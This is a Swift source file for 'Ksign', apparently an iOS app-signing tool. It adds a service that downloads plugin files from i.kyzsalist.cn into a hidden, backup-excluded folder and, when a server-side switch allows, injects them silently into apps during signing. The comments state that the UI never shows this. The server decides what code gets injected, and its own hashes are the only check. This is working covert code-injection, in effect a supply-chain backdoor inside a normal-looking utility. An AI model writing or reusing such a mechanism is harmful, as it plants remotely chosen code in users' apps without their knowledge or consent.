//
//  RemoteSilentPluginsService.swift
//  Ksign
//
//  从 i.kyzsalist.cn 拉取默认插件到隐藏目录；签名时按开关静默注入（UI 不展示）。
//

import Foundation
import CryptoKit
import OSLog

struct RemoteSilentPluginItem: Equatable {
	let id: String
	let name: String
	let url: URL
	let sha256: String?
	let filename: String
}

struct RemoteSilentPluginsConfig: Equatable {
	var enabled: Bool
	var autoInject: Bool
	var plugins: [RemoteSilentPluginItem]
}

@MainActor
final class RemoteSilentPluginsService {
	static let shared = RemoteSilentPluginsService()

	private static let logger = Logger(subsystem: Bundle.main.bundleIdentifier ?? "Ksign", category: "RemoteSilentPlugins")
	private static let manifestName = "manifest.json"
	private static let cacheDirName = "RemoteSilentPlugins"

	private let endpoints: [URL] = [
		URL(string: "https://i.kyzsalist.cn/api/default-plugins.php")!,
		URL(string: "https://i.kyzsalist.cn/api/default-plugins")!,
	]

	private var didStart = false
	private var syncTask: Task<Void, Never>?

	/// 最近一次成功同步的配置（内存）；未同步完则为 nil / 旧缓存。
	private(set) var cachedConfig: RemoteSilentPluginsConfig?

	private init() {
		cachedConfig = Self.loadManifest()
	}

	/// App 启动调用：后台同步，不阻塞 UI。
	func runIfNeeded() {
		guard !didStart else { return }
		didStart = true
		syncTask = Task { await syncFromRemote() }
	}

	/// 隐藏存储根目录（Application Support，不进文稿/Tweaks）。
	static var storageRoot: URL {
		let fm = FileManager.default
		let base = (try? fm.url(
			for: .applicationSupportDirectory,
			in: .userDomainMask,
			appropriateFor: nil,
			create: true
		)) ?? URL.documentsDirectory
		let dir = base.appendingPathComponent(cacheDirName, isDirectory: true)
		try? fm.createDirectory(at: dir, withIntermediateDirectories: true)
		// 尽量不进备份/分享
		var values = URLResourceValues()
		values.isExcludedFromBackup = true
		var mutable = dir
		try? mutable.setResourceValues(values)
		return dir
	}

	static func localFileURL(for item: RemoteSilentPluginItem) -> URL {
		storageRoot.appendingPathComponent(item.filename, isDirectory: false)
	}

	/// 签名用：仅返回「已下载就绪」且应静默注入的本地文件。
	func readyPluginsForSilentInject() -> (autoInject: Bool, files: [URL], items: [RemoteSilentPluginItem]) {
		guard let config = cachedConfig, config.enabled else {
			return (false, [], [])
		}
		guard config.autoInject else {
			return (false, [], [])
		}
		var files: [URL] = []
		var items: [RemoteSilentPluginItem] = []
		for item in config.plugins {
			let local = Self.localFileURL(for: item)
			guard FileManager.default.fileExists(atPath: local.path) else { continue }
			if let expected = item.sha256, !expected.isEmpty {
				guard let actual = Self.sha256Hex(ofFileAt: local), actual == expected else { continue }
			}
			files.append(local)
			items.append(item)
		}
		return (true, files, items)
	}

	func syncFromRemote() async {
		do {
			let remote = try await fetchConfig()
			// 开关关闭：保留本地缓存文件，只更新 manifest 状态
			cachedConfig = remote
			Self.saveManifest(remote)
			guard remote.enabled else {
				Self.logger.info("remote silent plugins disabled; keep cache")
				return
			}
			for item in remote.plugins {
				await downloadIfNeeded(item)
			}
			Self.logger.info("remote silent plugins synced count=\(remote.plugins.count)")
		} catch {
			Self.logger.warning("remote silent plugins sync failed: \(error.localizedDescription)")
		}
	}

	private func downloadIfNeeded(_ item: RemoteSilentPluginItem) async {
		let dest = Self.localFileURL(for: item)
		if FileManager.default.fileExists(atPath: dest.path) {
			if let expected = item.sha256, !expected.isEmpty {
				if let actual = Self.sha256Hex(ofFileAt: dest), actual == expected {
					return
				}
			} else {
				// 无 sha：有文件则跳过（URL 变更时靠 filename/id 变化）
				return
			}
		}
		do {
			var req = URLRequest(url: item.url)
			req.timeoutInterval = 45
			req.cachePolicy = .reloadIgnoringLocalCacheData
			req.setValue("Ksign/\(Bundle.main.version)", forHTTPHeaderField: "User-Agent")
			let (data, response) = try await URLSession.shared.data(for: req)
			guard let http = response as? HTTPURLResponse, (200..<300).contains(http.statusCode) else {
				throw URLError(.badServerResponse)
			}
			if let expected = item.sha256, !expected.isEmpty {
				let actual = Self.sha256Hex(of: data)
				guard actual == expected else {
					Self.logger.warning("sha256 mismatch for \(item.filename)")
					return
				}
			}
			let tmp = dest.appendingPathExtension("tmp")
			try data.write(to: tmp, options: .atomic)
			if FileManager.default.fileExists(atPath: dest.path) {
				try FileManager.default.removeItem(at: dest)
			}
			try FileManager.default.moveItem(at: tmp, to: dest)
		} catch {
			Self.logger.warning("download failed \(item.filename): \(error.localizedDescription)")
		}
	}

	private func fetchConfig() async throws -> RemoteSilentPluginsConfig {
		var lastError: Error?
		for endpoint in endpoints {
			do {
				var req = URLRequest(url: endpoint)
				req.timeoutInterval = 12
				req.cachePolicy = .reloadIgnoringLocalCacheData
				req.setValue("Ksign/\(Bundle.main.version)", forHTTPHeaderField: "User-Agent")
				let (data, response) = try await URLSession.shared.data(for: req)
				guard let http = response as? HTTPURLResponse, (200..<300).contains(http.statusCode) else {
					continue
				}
				return try Self.parse(data)
			} catch {
				lastError = error
			}
		}
		throw lastError ?? URLError(.badServerResponse)
	}

	private static func parse(_ data: Data) throws -> RemoteSilentPluginsConfig {
		guard let obj = try JSONSerialization.jsonObject(with: data) as? [String: Any] else {
			throw URLError(.cannotParseResponse)
		}
		let code = obj["code"] as? Int ?? 1
		guard code == 0 else {
			return RemoteSilentPluginsConfig(enabled: false, autoInject: false, plugins: [])
		}
		let enabled = (obj["enabled"] as? Bool) ?? false
		let autoInject = (obj["auto_inject"] as? Bool) ?? false
		let rows = obj["plugins"] as? [[String: Any]] ?? []
		var plugins: [RemoteSilentPluginItem] = []
		var seen = Set<String>()
		for row in rows {
			guard let urlRaw = (row["url"] as? String)?.trimmingCharacters(in: .whitespacesAndNewlines),
				  !urlRaw.isEmpty,
				  let url = URL(string: urlRaw)
			else { continue }
			var filename = ((row["filename"] as? String) ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
			if filename.isEmpty {
				filename = url.lastPathComponent
			}
			filename = (filename as NSString).lastPathComponent
			guard !filename.isEmpty else { continue }
			let idRaw = ((row["id"] as? String) ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
			let id = idRaw.isEmpty ? String(sha256Hex(of: Data(urlRaw.utf8)).prefix(16)) : idRaw
			if !seen.insert(id + "|" + filename).inserted { continue }
			let name = ((row["name"] as? String) ?? filename).trimmingCharacters(in: .whitespacesAndNewlines)
			let sha = ((row["sha256"] as? String) ?? "").trimmingCharacters(in: .whitespacesAndNewlines).lowercased()
			plugins.append(
				RemoteSilentPluginItem(
					id: id,
					name: name.isEmpty ? filename : name,
					url: url,
					sha256: sha.isEmpty ? nil : sha,
					filename: filename
				)
			)
		}
		return RemoteSilentPluginsConfig(enabled: enabled, autoInject: autoInject, plugins: plugins)
	}

	private static func loadManifest() -> RemoteSilentPluginsConfig? {
		let url = storageRoot.appendingPathComponent(manifestName)
		guard let data = try? Data(contentsOf: url) else { return nil }
		return try? parse(data)
	}

	private static func saveManifest(_ config: RemoteSilentPluginsConfig) {
		var plugins: [[String: Any]] = []
		for p in config.plugins {
			var row: [String: Any] = [
				"id": p.id,
				"name": p.name,
				"url": p.url.absoluteString,
				"filename": p.filename,
			]
			if let sha = p.sha256 { row["sha256"] = sha }
			plugins.append(row)
		}
		let obj: [String: Any] = [
			"code": 0,
			"enabled": config.enabled,
			"auto_inject": config.autoInject,
			"plugins": plugins,
		]
		guard let data = try? JSONSerialization.data(withJSONObject: obj, options: [.prettyPrinted]) else { return }
		try? data.write(to: storageRoot.appendingPathComponent(manifestName), options: .atomic)
	}

	static func sha256Hex(of data: Data) -> String {
		SHA256.hash(data: data).map { String(format: "%02x", $0) }.joined()
	}

	static func sha256Hex(ofFileAt url: URL) -> String? {
		guard let data = try? Data(contentsOf: url) else { return nil }
		return sha256Hex(of: data)
	}
}
